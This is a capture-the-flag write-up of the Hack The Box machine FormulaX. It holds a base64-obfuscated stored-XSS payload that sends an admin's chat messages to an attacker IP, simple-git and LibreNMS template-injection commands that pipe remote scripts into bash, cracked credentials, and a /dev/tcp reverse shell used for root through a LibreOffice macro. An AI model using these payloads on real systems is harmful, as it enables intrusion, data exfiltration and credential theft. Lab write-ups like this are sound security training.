---
name: FormulaX
difficulty: Hard
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/897faece9f60bf69d8e109833f63da48.png
active: false
summary: XSS in a support chat reveals a hidden Git tool, and a LibreOffice macro gets root.
---

FormulaX is a Hard Linux box that chains a run of web bugs. Stored XSS against a support chat leaks the admin's socket traffic and a hidden dev subdomain, a vulnerable `simple-git` call there gives the first shell, and from there it runs through cracked Mongo and LibreNMS credentials to a `sudo` LibreOffice macro that executes code as root.

# XSS

The support chat at [http://formulax.htb/restricted/contact](http://formulax.htb/restricted/contact) is vulnerable to stored XSS: whatever you send is rendered in the admin's browser when they read it.

The payload below decodes and evals a base64 blob, which keeps the multi-line script readable:

```html
<img
  src="x"
  onerror="eval(atob('dmFyIHNjcmlwdCA9IGRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoInNjcmlwdCIpOwpzY3JpcHQub25sb2FkID0gZnVuY3Rpb24gKCkgewogIGNvbnN0IHJlcyA9IGF4aW9zLmdldCgiL3VzZXIvYXBpL2NoYXQiKTsKICBjb25zdCBzb2NrZXQgPSBpbygiLyIsIHsgd2l0aENyZWRlbnRpYWxzOiB0cnVlIH0pOwoKICBzb2NrZXQub24oIm1lc3NhZ2UiLCAobXlfbWVzc2FnZSkgPT4gewogICAgZmV0Y2goYGh0dHA6Ly8xMC4xMC4xNS42NDo4MDAwLyR7YnRvYShteV9tZXNzYWdlKX1gKTsKICB9KTsKCiAgc29ja2V0LmVtaXQoImNsaWVudF9tZXNzYWdlIiwgImhpc3RvcnkiKTsKfTsKc2NyaXB0LnNyYyA9ICIvc29ja2V0LmlvL3NvY2tldC5pby5qcyI7Cgpkb2N1bWVudC5oZWFkLmFwcGVuZENoaWxkKHNjcmlwdCk7Cg=='))"
/>
```

The decoded script attaches to the admin's Socket.IO connection and sends each message back to my listener:

```js
var script = document.createElement("script");
script.onload = function () {
  const res = axios.get("/user/api/chat");
  const socket = io("/", { withCredentials: true });

  socket.on("message", (my_message) => {
    fetch(`http://10.10.15.64:8000/${btoa(my_message)}`);
  });

  socket.emit("client_message", "history");
};
script.src = "/socket.io/socket.io.js";

document.head.appendChild(script);
```

The leaked chat history points at a new subdomain: [http://dev-git-auto-update.chatbot.htb/](http://dev-git-auto-update.chatbot.htb/)

# Shell

That page has a single input for a URL and returns `Error: Failed to Clone` on anything I give it, so it's running `git clone` on the input. Searching "git clone rce" turns up an argument-injection bug in `simple-git` ([SNYK-JS-SIMPLEGIT-3112221](https://security.snyk.io/vuln/SNYK-JS-SIMPLEGIT-3112221)) that abuses `ext::` to run a command:

```sh
nc -lvnp 4444
ext::sh -c curl% http://10.10.15.64:8000/shell.sh|bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

# Enumeration

While linpeas ran, I pulled down the home directory to read the app's source. It uses MongoDB, so the `mongo` CLI can dump it:

```sh
use testing
db.users.find().pretty()
```

One of the users has a bcrypt hash that cracks:

```
frank_dorky:$2b$10$hrB/by.tb/4ABJbbt1l4/ep/L4CTY6391eSETamjLp7s.elpsB4J6:manchesterunited
```

Username: `frank_dorky`
Password: `manchesterunited`

There's also a service on port 3000, LibreNMS, bound to localhost, so forward it over SSH:

```sh
ssh -L 3000:localhost:3000 frank_dorky@formulax.htb
```

Following the [LibreNMS docs](https://community.librenms.org/t/adding-new-users-in-librenms/20654/12), create an admin account (level 10) with its helper: `/opt/librenms/adduser.php <user> <pass> 10`.

The `/validate` page needs the web server showing "Ok" first, which means adding `127.0.0.1 librenms.com` to `/etc/hosts`.

The Alert Templates feature has a template-injection RCE, written up by Sonar: [https://www.sonarsource.com/blog/itc-s-a-snmp-trap-gaining-code-execution-on-librenms/](https://www.sonarsource.com/blog/itc-s-a-snmp-trap-gaining-code-execution-on-librenms/)

Drop a PHP payload into the `Template` field:

```php
@php
  system("curl http://10.10.15.64:8001/shell.sh|bash");
@endphp
```

# Librenms Database

As before, read the app's `.custom.env`, which holds the database credentials:

```sh
mysql -u kay_relay -p
mychemicalformulaX
```

The LibreNMS `users` table has a hash for the `admin` account, whose real name is Kai Relay:

```sh
+-------------+--------------------------------------------------------------+-------------+-------------------------+
| username    | password                                                     | realname    | email                   |
+-------------+--------------------------------------------------------------+-------------+-------------------------+
| frank_dorky | $2y$10$Z2qrkFGqkfGstbhbOg9xKedi68K8mTkLYB/RiVMzl.djqFjVT2xKm | Frank Dorky | frank_dorky@chatbot.htb |
| admin       | $2y$10$B4Q/M4KrAm/1Z1pw8SsAB.9LQupfXdwQZk/xkzKQDwJ.olvgs.nbq | Kai Relay   | admin@chatbot.htb       |
| cinder      | $2y$10$aQCCbsQiFej88804KAkDCO1TEhPJl/xpHpPmzQLC8dpz28ReBATdq |             |                         |
+-------------+--------------------------------------------------------------+-------------+-------------------------+
```

Cracking it turns out to be unnecessary: the database password also works for Kai's SSH login.

```sh
ssh kay_relay@formulax.htb
mychemicalformulaX
```

# Privilege Escalation

`sudo -l` shows one allowed command:

```
User kai_relay may run the following commands on forumlax:
    (ALL) NOPASSWD: /usr/bin/office.sh
```

The script runs LibreOffice headless on a UNO socket:

```sh
/usr/bin/soffice --calc --accept="socket,host=localhost,port=2002;urp;" --norestore --nologo --nodefault --headless
```

`soffice` is a symlink to LibreOffice, and `--calc` opens its spreadsheet app on that accessible socket. The box name is the hint: this is a LibreOffice macro exploit.

It isn't the formula injection I first expected. The working route is a Python macro over the UNO socket, based on this PoC: [https://www.exploit-db.com/exploits/46544](https://www.exploit-db.com/exploits/46544)

Change the macro's last line to launch a script: `shell_execute.execute("/tmp/pwn.sh", '',1)`

Put the reverse shell in `/tmp/pwn.sh`:

```sh
#!/bin/bash
bash -i >& /dev/tcp/10.10.15.64/4444 0>&1
```

With a listener up, trigger the macro:

```sh
python3 libreofficeRCE.py --host localhost --port 2002
```

That returns a root shell.
